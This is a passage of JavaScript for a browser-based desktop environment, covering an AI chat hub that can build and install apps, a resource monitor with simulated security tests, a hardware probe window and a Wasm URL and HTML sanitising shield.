              '<div class="ai-tune-row">' +
                '<select id="byok-prov" class="os-sel"><option value="gemini">Google Gemini</option><option value="openai">OpenAI</option><option value="anthropic">Anthropic Claude</option></select>' +
                '<input id="byok-key" class="os-sel byok-in" type="password" placeholder="Paste API key (kept in sessionStorage only)…">' +
                '<button type="button" class="primary xs" id="byok-save">Connect</button>' +
              '</div>' +
            '</div>' +
          '</div>' +
        '</div>';

      win.bodyEl.querySelector('#ai-tab-chat').onclick = () => switchAiHubTab('chat');
      win.bodyEl.querySelector('#ai-tab-packages').onclick = () => switchAiHubTab('packages');
      win.bodyEl.querySelector('#ai-tab-engines').onclick = () => switchAiHubTab('engines');
      win.bodyEl.querySelector('#pkg-go-ai').onclick = () => switchAiHubTab('chat');
      win.bodyEl.querySelector('#ai-rescan').onclick = () => refreshAiDiscovery();
      win.bodyEl.querySelector('#ai-chat-clear').onclick = () => { chatHistory = []; renderChatFeed(); };
      win.bodyEl.querySelector('#byok-save').onclick = () => {
        const p = $('byok-prov').value, k = $('byok-key').value.trim();
        if (!k) return;
        try { sessionStorage.setItem('jot_os_byok_key_' + p, k); } catch {}
        $('byok-key').value = '';
        activeAiChoice = { provider: p, model: (AI_SUBMODELS[p] && AI_SUBMODELS[p][0].v) || '', submodel: '', effort: '' };
        refreshAiDiscovery();
        notify('Connected BYOK ' + p + ' (session only)', 'ok');
      };
      const SEND_HTML = '<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M2.01 21 23 12 2.01 3 2 10l15 2-15 2z"/></svg><span>Send</span>';
      const STOP_HTML = '<svg viewBox="0 0 24 24" aria-hidden="true"><rect x="5" y="5" width="14" height="14" rx="2"/></svg><span>Stop</span>';
      const setSendBusy = busy => {
        const b = $('ai-send-go');
        if (!b) return;
        b.classList.toggle('stop-mode', busy);
        b.title = busy ? 'Stop and edit message' : 'Send (Enter)';
        b.innerHTML = busy ? STOP_HTML : SEND_HTML;
      };

      // Drag splitter bar between chat feed and input (1:1 cursor follow) + auto-grow on multiline typing
      let manualComposerH = 0;
      const taInput = win.bodyEl.querySelector('#ai-win-prompt');
      const syncTextareaAutoHeight = () => {
        if (!taInput || manualComposerH > 0) return;
        taInput.style.height = 'auto';
        const h = Math.max(46, Math.min(180, taInput.scrollHeight + 2));
        taInput.style.height = h + 'px';
      };
      if (taInput) taInput.addEventListener('input', syncTextareaAutoHeight);
      const grip = win.bodyEl.querySelector('#ai-composer-grip');
      if (grip) {
        grip.onmousedown = ev => {
          ev.preventDefault();
          if (!taInput) return;
          const startY = ev.clientY, startH = taInput.getBoundingClientRect().height;
          const onMove = me => {
            const nh = Math.max(46, Math.min(260, Math.round(startH + (startY - me.clientY))));
            manualComposerH = nh;
            taInput.style.height = nh + 'px';
          };
          const onUp = () => {
            window.removeEventListener('mousemove', onMove);
            window.removeEventListener('mouseup', onUp);
          };
          window.addEventListener('mousemove', onMove);
          window.addEventListener('mouseup', onUp);
        };
        grip.ondblclick = () => { manualComposerH = 0; syncTextareaAutoHeight(); };
      }

      const stopActiveAiCall = () => {
        if (!activeAiAbort) return;
        try { activeAiAbort.abort(); } catch {}
        activeAiAbort = null;
        if (activeAiUserMsgId) {
          rewindAndEditChatMsg(activeAiUserMsgId);
          activeAiUserMsgId = 0;
        }
        notify('Stopped — edit your message and resend', '');
      };

      const runInChatBuild = async (specPrompt, userDisplayText = '') => {
        if (aiCallInFlight) return;
        const t0 = Date.now(), label = formatAiLabel();
        const ctrl = new AbortController();
        activeAiAbort = ctrl;
        aiCallInFlight = true;
        setSendBusy(true);
        renderAiHub();
        if (userDisplayText) {
          const um = { id: ++chatMsgSeq, role: 'user', text: userDisplayText, ts: t0 };
          activeAiUserMsgId = um.id;
          chatHistory.push(um);
        }
        const historyLines = ['[0s] ▶ Starting verified app build via ' + label];
        let liveStatus = 'Round 1/5: Generating program with AI…';
        const buildMsg = { id: ++chatMsgSeq, role: 'build', label: 'Verified App Builder · ' + label, text: historyLines[0] + '\n[0s] ⏳ ' + liveStatus, ts: t0 };
        chatHistory.push(buildMsg);
        renderChatFeed();
        const updateBuildCard = () => {
          const sec = Math.floor((Date.now() - t0) / 1000);
          buildMsg.text = historyLines.join('\n') + (liveStatus ? '\n[' + sec + 's] ⏳ ' + liveStatus : '');
          updateChatMsgInPlace(buildMsg);
        };
        const iv = setInterval(updateBuildCard, 1000);
        try {
          const r = await createAppWithAi(specPrompt, -1, st => {
            const sec = Math.floor((Date.now() - t0) / 1000);
            const mr = st.maxRounds || 5;
            if (st.status === 'GENERATING' || st.status === 'REPAIRING') {
              liveStatus = 'Round ' + st.round + '/' + mr + ': ' + (st.status === 'GENERATING' ? 'Generating with AI' : 'Auto-repairing with AI') + '…';
            } else if (st.status === 'VERIFYING') {
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': Received ' + (st.bytes || 0) + ' B → running SMT formal verifier & Wasm compiler…');
              liveStatus = 'Round ' + st.round + '/' + mr + ': Proving safety & compiling…';
            } else if (st.status === 'REJECTED') {
              const d = st.diagnostics && st.diagnostics[0];
              const why = d ? (d.code + (d.line ? ' L' + d.line : '') + ': ' + d.message) : (st.reason || 'rejected');
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': ✖ Blocked by zero-trust gate (' + why.slice(0, 110) + ') → auto-repairing');
              liveStatus = '';
            } else if (st.status === 'VERIFIED') {
              historyLines.push('[' + sec + 's]   Round ' + st.round + '/' + mr + ': ✔ Mathematically proven safe & compiled (JOT-WASM-CERT/1)');
              liveStatus = 'Mounting app window…';
            }
            updateBuildCard();
          }, ctrl.signal);
          liveStatus = '';
          const sec = Math.floor((Date.now() - t0) / 1000);
          if (r.ok) {
            recentlyInstalledId = 'ai:' + r.unit;
            setTimeout(() => { recentlyInstalledId = ''; renderRail(); }, 2200);
            historyLines.push('[' + sec + 's] ✅ Installed "' + r.unit + '" in ' + r.rounds + ' round(s)!');
            buildMsg.action = { label: '▶ Focus ' + r.unit, appId: 'ai:' + r.unit };
            renderPackagesTab();
          } else {
            historyLines.push('[' + sec + 's] ❌ Build failed after ' + r.rounds + ' round(s): ' + r.reason);
          }
          updateBuildCard();
        } catch (e) {
          liveStatus = '';
          if (e && e.name === 'AbortError') return;
          historyLines.push('[' + Math.floor((Date.now() - t0) / 1000) + 's] ❌ Error: ' + e.message);
          updateBuildCard();
        } finally {
          clearInterval(iv);
          if (activeAiAbort === ctrl) activeAiAbort = null;
          activeAiUserMsgId = 0;
          aiCallInFlight = false;
          setSendBusy(false);
          renderAiHub();
        }
      };

      const sendUnifiedMessage = async (overrideText = '') => {
        if (aiCallInFlight) { stopActiveAiCall(); return; }
        const inp = $('ai-win-prompt');
        const q = (overrideText || (inp ? inp.value : '')).trim();
        if (!q) return;
        if (!overrideText && inp) inp.value = '';

        // 1. Direct build or catalog package install intent inside conversation
        const direct = detectDirectChatAction(q);
        if (direct && direct.kind === 'pkg') {
          const t0 = Date.now();
          chatHistory.push({ id: ++chatMsgSeq, role: 'user', text: q, ts: t0 });
          await installPackage(direct.pkgId, true);
          chatHistory.push({
            id: ++chatMsgSeq, role: 'assistant', label: 'jot OS Package Manager',
            text: '**' + direct.label + '** をインストールして起動しました！',
            action: { label: '▶ Focus ' + direct.label, appId: direct.pkgId },
            ts: Date.now(),
          });
          renderChatFeed();
          return;
        }
        if (direct && direct.kind === 'build') {
          await runInChatBuild(direct.prompt, q);
          return;
        }

        // 2. Natural multi-turn AI chat (with optional AI-triggered [[BUILD_APP:]] / [[INSTALL_PKG:]])
        const t0 = Date.now(), label = formatAiLabel();
        const ctrl = new AbortController();
        activeAiAbort = ctrl;
        const userMsg = { id: ++chatMsgSeq, role: 'user', text: q, ts: t0 };
        activeAiUserMsgId = userMsg.id;
        chatHistory.push(userMsg);
        const pendingMsg = { id: ++chatMsgSeq, role: 'assistant', label, typing: true, text: 'Thinking via ' + label + '… (0s)', ts: t0 };
        chatHistory.push(pendingMsg);
        setSendBusy(true);
        renderChatFeed();
        const iv = setInterval(() => {
          pendingMsg.text = 'Thinking via ' + label + '… (' + Math.floor((Date.now() - t0) / 1000) + 's)';
          updateChatMsgInPlace(pendingMsg);
        }, 1000);
        let followBuild = '', followPkg = '', aborted = false;
        try {
          const rawAns = await askAiChat(q, true, ctrl.signal);
          let cleanAns = rawAns;
          const bMatch = cleanAns.match(/\[\[BUILD_APP:\s*([^\]]+)\]\]/i);
          if (bMatch) { followBuild = bMatch[1].trim(); cleanAns = cleanAns.replace(bMatch[0], '').trim(); }
          const pMatch = cleanAns.match(/\[\[INSTALL_PKG:\s*([a-z0-9_-]+)\]\]/i);
          if (pMatch) { followPkg = pMatch[1].trim().toLowerCase(); cleanAns = cleanAns.replace(pMatch[0], '').trim(); }
          pendingMsg.typing = false;
          pendingMsg.text = cleanAns || (followBuild ? 'わかりました！検証済みアプリとしてビルド＆インストールを開始します。' : (followPkg ? 'インストールを開始します。' : rawAns));
          updateChatMsgInPlace(pendingMsg);
        } catch (e) {
          if (e && e.name === 'AbortError') aborted = true;
          else {
            pendingMsg.typing = false;
            pendingMsg.text = 'AI error: ' + e.message;
            updateChatMsgInPlace(pendingMsg);
          }
        } finally {
          clearInterval(iv);
          if (activeAiAbort === ctrl) activeAiAbort = null;
          activeAiUserMsgId = 0;
          setSendBusy(false);
        }
        if (aborted) return;
        if (followPkg && WASM_BUILTIN.some(b => b.id === followPkg)) {
          await installPackage(followPkg, true);
          const b = WASM_BUILTIN.find(x => x.id === followPkg);
          pendingMsg.action = { label: '▶ Focus ' + b.label, appId: b.id };
          updateChatMsgInPlace(pendingMsg);
        }
        if (followBuild) {
          await runInChatBuild(followBuild, '');
        }
      };

      win.bodyEl.querySelectorAll('[data-send]').forEach(b => { b.onclick = () => sendUnifiedMessage(b.dataset.send); });
      win.bodyEl.querySelectorAll('[data-build]').forEach(b => { b.onclick = () => runInChatBuild(b.dataset.build, b.dataset.label || b.dataset.build); });

      win.bodyEl.querySelector('#ai-hub-model').onchange = e => {
        const v = e.target.value, cus = $('ai-hub-model-custom');
        if (v === '__custom__') {
          if (cus) { cus.hidden = false; cus.focus(); }
          activeAiChoice.submodel = cus ? cus.value.trim() : '';
        } else {
          if (cus) cus.hidden = true;
          activeAiChoice.submodel = v;
        }
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
        renderStatusBarPills();
      };
      win.bodyEl.querySelector('#ai-hub-model-custom').oninput = e => {
        activeAiChoice.submodel = e.target.value.trim();
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
      };
      win.bodyEl.querySelector('#ai-hub-effort').onchange = e => {
        activeAiChoice.effort = e.target.value;
        if ($('ai-active-lbl')) $('ai-active-lbl').textContent = 'Active: ' + formatAiLabel();
      };

      win.bodyEl.querySelector('#ai-win-prompt').onkeydown = ev => {
        if (ev.key === 'Enter' && !ev.shiftKey) { ev.preventDefault(); sendUnifiedMessage(); }
      };

      win.bodyEl.querySelector('#ai-win-form').onsubmit = ev => {
        ev.preventDefault();
        sendUnifiedMessage();
      };
    }
    switchAiHubTab(initialTab);
    refreshAiDiscovery();
    return win;
  }

  function renderAiHub() {
    const cards = $('ai-cards');
    const lbl = $('ai-active-lbl');
    if (lbl) lbl.textContent = (aiCallInFlight ? '⏳ ' : 'Active: ') + formatAiLabel();
    syncAiModelEffortSelects();
    if (!cards) return;
    cards.replaceChildren(...lastAiScan.discovered.map(d => {
      const isSelected = activeAiChoice.model === d.model && d.available;
      const card = document.createElement('div');
      card.className = 'ai-card' + (d.available ? ' avail' : '') + (isSelected ? ' picked' : '');
      const chip = !d.available ? '○ Offline' : (isSelected && aiCallInFlight ? '● BUSY' : isSelected ? '● ACTIVE' : '● READY');
      card.innerHTML =
        '<div class="ai-card-top"><b>' + d.name + '</b><span class="ai-chip-st">' + chip + '</span></div>' +
        '<div class="dim xs-note">' + d.kind + ' · ' + d.cost + (d.latencyMs ? ' · ' + d.latencyMs + ' ms' : '') + '</div>' +
        '<div class="dim xs-note">' + d.note + '</div>';
      if (d.available && d.provider !== 'browser') {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.className = isSelected ? 'good xs' : 'xs';
        btn.textContent = isSelected ? 'Selected' : 'Use this AI';
        btn.onclick = () => {
          activeAiChoice = defaultChoiceForAi(d);
          renderAiHub();
          renderStatusBarPills();
          notify('Active AI -> ' + formatAiLabel(), 'ok');
        };
        card.appendChild(btn);
      }
      return card;
    }));
  }

  // ---- 5. Graphical Resource Monitor (Live Charts + 64-Frame PMM Grid + Security Audits) -----------------------
  function openMonitorWindow() {
    const win = createOrFocusWindow({ id: 'monitor', appId: 'monitor', kind: 'native', title: 'Resource Monitor & Shield', icon: '◈', w: 740, h: 530, x: 180, y: 36 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="mon-wrap">' +
          '<div class="desk-kpis">' +
            '<div><dt>ACTIVE APPS</dt><dd id="desk-kpi-active">0 / 4</dd></div>' +
            '<div><dt>FRAME RATE</dt><dd id="desk-kpi-fps">60 FPS</dd></div>' +
            '<div><dt>SCHEDULER</dt><dd id="desk-kpi-sched">0</dd></div>' +
            '<div><dt>IPC SHIELD</dt><dd id="desk-kpi-ipc">0 / 0</dd></div>' +
            '<div><dt>EXEC TIME</dt><dd id="desk-kpi-exec">0 us</dd></div>' +
            '<div><dt>PMM FRAMES</dt><dd id="desk-kpi-pmm">0 / 64</dd></div>' +
          '</div>' +
          '<div class="mon-charts">' +
            '<div class="mon-sec"><h3>Real-Time Frame Pacing (amber ms) &amp; Wasm Compute (teal us)</h3><canvas id="mon-graph" width="420" height="96"></canvas></div>' +
            '<div class="mon-sec"><h3>Kernel Memory Map (4 Task Arenas + 64 IPC Frames)</h3><div id="mon-pmm-grid" class="pmm-grid"></div></div>' +
          '</div>' +
          '<p id="desk-status" class="desk-banner-msg">All apps mathematically proven safe.</p>' +
          '<div id="desk-esc-alert" class="desk-esc-alert" hidden><span id="desk-esc-msg"></span><button id="desk-esc-go" type="button" class="primary xs">Auto-Optimize with AI</button></div>' +
          '<div class="mon-sec"><h3>Running Sandboxed Processes</h3><div id="mon-procs" class="mon-procs"></div></div>' +
          '<div class="mon-split">' +
            '<div class="mon-sec">' +
              '<h3>Capability IPC &amp; Isolation Test</h3>' +
              '<div class="ipc-row"><b>ep0</b> <select id="desk-ipc-src-0"><option value="0">Slot 0</option><option value="1">Slot 1</option><option value="2">Slot 2</option><option value="3">Slot 3</option></select> → <select id="desk-ipc-dst-0"><option value="0">Slot 0</option><option value="1" selected>Slot 1</option><option value="2">Slot 2</option><option value="3">Slot 3</option></select> <button id="desk-ipc-toggle-0" type="button" class="xs">Grant</button></div>' +
              '<p id="desk-ipc-st-0" class="dim xs-note">Disconnected</p>' +
              '<div class="mcp-row"><button id="desk-ipc-forge" type="button" class="warn-btn xs">Test Forged IPC Attack</button><button id="mon-open-opt" type="button" class="xs">Self-Optimizer Lab</button></div>' +
            '</div>' +
            '<div class="mon-sec">' +
              '<h3>Signed Persistent Vault (SHA-256)</h3>' +
              '<div class="mcp-row">' +
                '<button id="desk-vault-save" type="button" class="primary xs">Seal &amp; Save</button>' +
                '<button id="desk-vault-restore" type="button" class="xs">Restore</button>' +
                '<button id="desk-vault-tamper" type="button" class="warn-btn xs">Test 1-Bit Tamper</button>' +
                '<button id="desk-vault-export" type="button" class="ghost xs">Export PC</button>' +
                '<button id="desk-vault-clear" type="button" class="ghost xs">Clear</button>' +
              '</div>' +
              '<p id="mon-vault-meta" class="dim xs-note">Ready</p>' +
            '</div>' +
          '</div>' +
          '<div class="mon-sec"><h3>Kernel Security Audit Log</h3><ol id="desk-log" class="log mon-log"></ol></div>' +
        '</div>';
      win.bodyEl.querySelector('#desk-ipc-toggle-0').onclick = () => {
        if (ipcRoutes[0].active) revokeIpcRoute(0);
        else grantIpcRoute(0, Number($('desk-ipc-src-0').value), Number($('desk-ipc-dst-0').value));
      };
      win.bodyEl.querySelector('#desk-ipc-forge').onclick = () => testForgedIpc(0);
      win.bodyEl.querySelector('#desk-vault-save').onclick = () => saveVault(false);
      win.bodyEl.querySelector('#desk-vault-restore').onclick = () => restoreVault(false);
      win.bodyEl.querySelector('#desk-vault-tamper').onclick = () => tamperVaultAudit();
      win.bodyEl.querySelector('#desk-vault-export').onclick = async () => {
        await saveVault(true);
        const rec = await storageGetVault();
        if (rec && sys()) { sys().downloadLocalFile('jot-os-workspace-' + rec.sha256.slice(0, 10) + '.json', JSON.stringify(rec, null, 2), 'application/json'); notify('Exported signed Workspace JSON to PC', 'ok'); }
      };
      win.bodyEl.querySelector('#desk-vault-clear').onclick = async () => {
        await storageClearVault();
        lastVaultInfo = { verified: false, sha256: '', savedAt: 0, apps: 0, elites: 0 };
        notify('Vault cleared', ''); renderMonitorWindow();
      };
      win.bodyEl.querySelector('#desk-esc-go').onclick = () => optimizeSlotWithAi(dk ? dk.num(DW.escSlot) : focusedSlot);
      win.bodyEl.querySelector('#mon-open-opt').onclick = () => window.__jotSwitchTab && window.__jotSwitchTab('opt');
    }
    renderMonitorWindow();
    return win;
  }

  function drawResourceGraph() {
    const cv = $('mon-graph');
    if (!cv) return;
    const ctx = cv.getContext('2d');
    const w = cv.width, h = cv.height;
    ctx.fillStyle = '#070a10';
    ctx.fillRect(0, 0, w, h);
    ctx.strokeStyle = 'rgba(255,255,255,0.06)';
    ctx.lineWidth = 1;
    for (let y = 24; y < h; y += 24) { ctx.beginPath(); ctx.moveTo(0, y); ctx.lineTo(w, y); ctx.stroke(); }
    // 16.6 ms reference dashed line
    const y16 = h - 8 - (16.67 / 33.33) * (h - 22);
    ctx.strokeStyle = 'rgba(240,168,72,0.22)';
    ctx.beginPath(); ctx.moveTo(0, y16); ctx.lineTo(w, y16); ctx.stroke();
    if (resHistory.length >= 2) {
      // Amber trace: real-time frame pacing (ms, 0..33.3 ms) — always visibly alive at 60 Hz!
      ctx.strokeStyle = '#f0a848'; ctx.lineWidth = 1.6; ctx.beginPath();
      resHistory.forEach((pt, i) => {
        const x = (i / Math.max(1, resHistory.length - 1)) * w;
        const clampedMs = Math.max(0, Math.min(33.33, pt.frameMs || 16.67));
        const y = h - 8 - (clampedMs / 33.33) * (h - 22);
        if (i === 0) ctx.moveTo(x, y); else ctx.lineTo(x, y);
      });
      ctx.stroke();
      // Teal trace: sandboxed Wasm compute time (us)
      const maxUs = Math.max(500, ...resHistory.map(r => r.totalUs));
      ctx.strokeStyle = '#48d4ba'; ctx.lineWidth = 1.8; ctx.beginPath();
      resHistory.forEach((pt, i) => {
        const x = (i / Math.max(1, resHistory.length - 1)) * w;
        const y = h - 8 - (pt.totalUs / maxUs) * (h - 22);
        if (i === 0) ctx.moveTo(x, y); else ctx.lineTo(x, y);
      });
      ctx.stroke();
    }
    const last = resHistory[resHistory.length - 1];
    ctx.font = '10px ui-monospace, Consolas, monospace';
    ctx.fillStyle = '#f0a848';
    ctx.fillText('Frame ' + (last ? last.frameMs.toFixed(1) : '16.7') + 'ms', 6, 12);
    ctx.fillStyle = '#48d4ba';
    ctx.fillText('Wasm ' + (last ? last.totalUs : 0) + 'us', 105, 12);
    ctx.fillStyle = '#8fa3bd';
    ctx.fillText('Tick #' + (dk ? dk.num(DW.ticks) : 0), w - 92, 12);
  }

  function renderMonitorWindow() {
    if (!dk) return;
    if ($('desk-kpi-active')) $('desk-kpi-active').textContent = dk.num(DW.activeSlots) + ' / 4';
    if ($('desk-kpi-fps')) $('desk-kpi-fps').textContent = deskFps + ' FPS · ' + deskDropped + ' drop';
    if ($('desk-kpi-sched')) $('desk-kpi-sched').textContent = dk.num(DW.switches).toLocaleString('en');
    if ($('desk-kpi-ipc')) $('desk-kpi-ipc').textContent = dk.num(DW.ipcDelivered) + ' ok / ' + dk.num(DW.ipcRefused) + ' blk';
    if ($('desk-kpi-pmm')) $('desk-kpi-pmm').textContent = dk.num(DW.pmmInUse) + ' / 64';
    if ($('desk-kpi-exec')) $('desk-kpi-exec').textContent = dk.num(DW.totalExecUs) + ' us';

    drawResourceGraph();
    const pmmEl = $('mon-pmm-grid');
    if (pmmEl) {
      const bm = dk.pmmBitmap();
      const cells = [];
      for (let i = 0; i < 64; i++) {
        const d = document.createElement('i');
        const ipcUsed = ((bm >> BigInt(i)) & 1n) === 1n;
        const slotIdx = Math.floor(i / 4);
        const arenaActive = i < 16 && slots[slotIdx] && slots[slotIdx].state > 0;
        d.className = 'pmm-c' + (ipcUsed ? ' used' : arenaActive ? ' slot-arena' : '');
        d.title = ipcUsed ? 'IPC Frame #' + i + ' (in use)' : arenaActive ? 'Task Slot #' + slotIdx + ' Wasm Arena' : 'Free Kernel Frame #' + i;
        cells.push(d);
      }
      pmmEl.replaceChildren(...cells);
    }

    const procs = $('mon-procs');
    if (procs) {
      procs.replaceChildren(...slots.map(s => {
        const row = document.createElement('div');
        row.className = 'mon-proc-row';
        const pct = s.state === 1 ? Math.min(100, Math.max(5, Math.round(s.execUs / 12))) : 0;
        const nameEl = document.createElement('span');
        nameEl.innerHTML = '<b>#' + s.idx + '</b> ' + (s.state > 0 ? s.icon : '◇') + ' ' + (s.state > 0 ? s.label : 'Empty');
        const barEl = document.createElement('div');
        barEl.className = 'proc-bar';
        const fillEl = document.createElement('span');
        fillEl.className = 'proc-fill';
        fillEl.style.width = pct + '%'; // CSSOM assignment (CSP style-src 'self' compliant!)
        barEl.appendChild(fillEl);
        const statEl = document.createElement('span');
        statEl.className = 'dim';
        statEl.textContent = s.state === 1 ? s.execUs + ' us' : (s.state === 2 && s.source ? 'paused' : 'idle');
        row.append(nameEl, barEl, statEl);
        if (s.state > 0 && s.source) {
          const b = document.createElement('button');
          b.type = 'button'; b.className = 'xs'; b.textContent = '⚡ Tune';
          b.onclick = () => optimizeSlotWithAi(s.idx);
          row.appendChild(b);
        }
        return row;
      }));
    }
    const r0 = ipcRoutes[0];
    if ($('desk-ipc-st-0')) $('desk-ipc-st-0').textContent = r0.active ? 'GRANTED (Slot ' + r0.src + ' → Slot ' + r0.dst + ' · ' + dk.num(DW.ipcBase + 7) + ' msgs)' : 'Revoked';
    if ($('desk-ipc-toggle-0')) $('desk-ipc-toggle-0').textContent = r0.active ? 'Revoke' : 'Grant';
    if ($('mon-vault-meta')) {
      $('mon-vault-meta').textContent = lastVaultInfo.verified
        ? 'SHA-256 VERIFIED: ' + lastVaultInfo.sha256.slice(0, 20) + '… (' + Object.keys(vfs).length + ' files)'
        : 'Unsaved (' + Object.keys(vfs).length + ' files)';
    }
    const esc = dk.num(DW.escActive) === 1;
    if ($('desk-esc-alert')) {
      $('desk-esc-alert').hidden = !esc;
      if (esc) $('desk-esc-msg').textContent = 'Slot #' + dk.num(DW.escSlot) + ' (' + slots[dk.num(DW.escSlot)].label + ') needs tuning';
    }
    renderStatusBarPills();
    drainDeskLog();
  }

  function drainDeskLog() {
    if (!dk) return;
    const { total, lines } = dk.readLog();
    if (total === lastLogCount && $('desk-log') && $('desk-log').childElementCount > 0) return;
    lastLogCount = total;
    const ul = $('desk-log');
    if (!ul) return;
    ul.replaceChildren(...lines.map(line => {
      const li = document.createElement('li');
      li.textContent = line;
      if (/TAMPER|refused/.test(line)) li.className = 'reject-line';
      else if (/VERIFIED|sealed|cleared/.test(line)) li.className = 'heal-line';
      else if (/grant|delivered/.test(line)) li.className = 'evolve-line';
      return li;
    }));
    ul.scrollTop = ul.scrollHeight;
  }

  // ---- 6. Devices & Interfaces Window (Live Hardware & Local Link Recognition) ---------------------------------
  async function refreshDevices() {
    if (!sys()) return null;
    lastHwProbe = await sys().probeInterfaces(deskFps);
    renderDevicesWindow();
    return lastHwProbe;
  }

  function openDevicesWindow() {
    const win = createOrFocusWindow({ id: 'devices', appId: 'devices', kind: 'native', title: 'Devices & Interfaces', icon: '⏣', w: 610, h: 460, x: 240, y: 64 });
    if (!win.bodyEl.dataset.wired) {
      win.bodyEl.dataset.wired = '1';
      win.bodyEl.innerHTML =
        '<div class="hub-wrap">' +
          '<div class="hub-head"><div><b>Detected Hardware &amp; Browser Interfaces</b><p class="dim xs-note">Live capabilities probed from your machine &amp; loopback local bridge.</p></div><button type="button" class="primary xs" id="dev-scan">↻ Re-probe</button></div>' +
          '<div id="dev-grid" class="dev-grid"></div>' +
        '</div>';
      win.bodyEl.querySelector('#dev-scan').onclick = () => refreshDevices();
    }
    if (lastHwProbe) renderDevicesWindow();
    refreshDevices();
    return win;
  }

  function renderDevicesWindow() {
    const grid = $('dev-grid');
    if (!grid || !lastHwProbe) return;
    const h = lastHwProbe;
    const padLive = sys() ? sys().pollGamepads() : { connected: false, pads: [] };
    const sinkCount = (h.audio.outputs && h.audio.outputs.length) || 1;
    const cards = [
      ['CPU & Compute', h.cpu.cores + ' logical cores · ' + (h.cpu.memoryGB ? h.cpu.memoryGB + ' GB RAM' : 'RAM hidden'), 'Platform: ' + h.cpu.platform + ' · Wasm SIMD: ' + (h.cpu.wasmSimd ? 'Supported' : 'No')],
      ['Graphics / GPU', h.display.gpu.api + ' · ' + h.display.gpu.vendor, h.display.gpu.renderer],
      ['Display & HD ABI', h.display.viewport + ' viewport (screen ' + h.display.screen + ')', 'DPR ' + h.display.dpr + 'x · Live ' + h.display.fps + ' FPS · ABI v3 640×360 HD ready'],
      ['Audio Output (Speakers / Earphones)', h.audio.sampleRate + ' Hz WebAudio · ' + sinkCount + ' output device(s)', 'Volume: ' + h.audio.volume + '% · ' + (h.audio.muted ? 'Muted' : 'Active') + ' · Switchable: ' + (h.audio.sinkSupported ? 'Yes (in 🔊 Volume)' : 'Browser default')],
      ['Gamepad & HID Input', padLive.connected ? '🎮 ' + padLive.pads[0].id : 'Keyboard · Pointer' + (h.input.touch ? ' · Touch' : ''), padLive.connected ? ('Stick (' + padLive.pads[0].ax + ', ' + padLive.pads[0].ay + ') · Buttons: ' + (padLive.pads[0].pressed.join(', ') || 'idle')) : 'Plug in Xbox / PlayStation / Switch / USB pad & press any button'],
      ['Local PC Bridge', h.localLink.bridgeConnected ? 'ONLINE (' + h.localLink.bridgePingMs + ' ms loopback)' : 'Offline (start run_os_demo.ps1)', 'Host: ' + h.localLink.hostOrigin + ' · AIs: ' + (h.localLink.bridgeModels.join(', ') || 'none')],
      ['Local Storage & Sync', 'Storage: ' + h.localLink.storage.usageMB + ' / ' + h.localLink.storage.quotaMB + ' MB', 'Drag-Drop: Yes · Clipboard API: ' + (h.localLink.clipboardApi ? 'Ready' : 'No') + ' · FS Access: ' + (h.localLink.fileSystemAccess ? 'Yes' : 'Fallback')],
    ];
    grid.replaceChildren(...cards.map(([title, main, sub]) => {
      const el = document.createElement('div');
      el.className = 'dev-card';
      el.innerHTML = '<b>' + title + '</b><div class="dev-main"></div><div class="dim xs-note"></div>';
      el.querySelector('.dev-main').textContent = main;
      el.querySelector('.xs-note').textContent = sub;
      return el;
    }));
  }

  // ---- 7. Fast & Safe Wasm-Shielded Multi-Tab jot Browser (Phase 4.16C · GitHub Pages Ready) -------------------
  const SHIELD_MAGIC = 5354586449852009521n; // "JOTSHLD1"
  const SHIELD_VERDICT_NAMES = ['SAFE_WEB', 'SAFE_JOT_INTERNAL', 'SAFE_LOCAL_VFS', 'BLOCKED_PROTOCOL', 'BLOCKED_CRED_PHISH'];

  async function ensureWebShield() {
    if (webShield) return webShield;
    const bytes = await fetch('./jot_browser_shield.wasm').then(r => {
      if (!r.ok) throw new Error('HTTP ' + r.status + ' loading jot_browser_shield.wasm');
      return r.arrayBuffer();
    });
    const { instance } = await WebAssembly.instantiate(bytes, {});
    const x = instance.exports;
    const inAt = x['region.In'].value;
    const outAt = x['region.Out'].value;
    const stAt = x['region.Stats'].value;
    const mem = new Uint8Array(x.memory.buffer);
    const dv = new DataView(x.memory.buffer);
    const call = (cmd, len) => BigInt.asUintN(64, x.jot_browser_shield(BigInt(cmd), BigInt(len), inAt, outAt, stAt));
    const stat = k => Number(dv.getBigUint64(stAt + k * 8, true));
    webShield = {
      bytes: bytes.byteLength,
      checkUrl(rawUrl) {
        const b = enc.encode(String(rawUrl || '')).subarray(0, 4096);
        mem.set(b, inAt);
        const t0 = performance.now();
        const v = Number(call(1, b.length));
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        return {
          verdict: v,
          kind: SHIELD_VERDICT_NAMES[v] || 'UNKNOWN',
          blocked: v === 3 || v === 4,
          reason: v === 3 ? 'Dangerous protocol or control byte blocked (javascript:/data:/vbscript:/file:)'
            : v === 4 ? 'Credential-phishing URL authority (user:pass@host) blocked' : '',
          execUs, magicOk,
        };
      },
      sanitizeHtml(rawHtml) {
        const b = enc.encode(String(rawHtml || '')).subarray(0, 65535);
        mem.set(b, inAt);
        const t0 = performance.now();
        const outLen = Number(call(2, b.length));
        const cleanText = dec.decode(mem.subarray(outAt, outAt + Math.min(65535, outLen))).trim();
        const bytesIn = stat(1), bytesOut = stat(2), scriptsStripped = stat(3), embedsStripped = stat(4), handlersStripped = stat(5), tagsSeen = stat(6);
        const magicOk = dv.getBigUint64(stAt + 8 * 8, true) === SHIELD_MAGIC;
        const titleLen = Number(call(3, b.length));
        const title = titleLen > 0 ? dec.decode(mem.subarray(outAt, outAt + Math.min(255, titleLen))).trim() : '';
        const execUs = Math.max(1, Math.round((performance.now() - t0) * 1000));
        return { title, cleanText, bytesIn, bytesOut, scriptsStripped, embedsStripped, handlersStripped, tagsSeen, execUs, magicOk };
      },
    };
    return webShield;
  }

  function normalizeBrowserInput(raw) {
    const s = String(raw || '').trim();
    if (!s) return { url: 'jot://home', isSearch: false, query: '' };
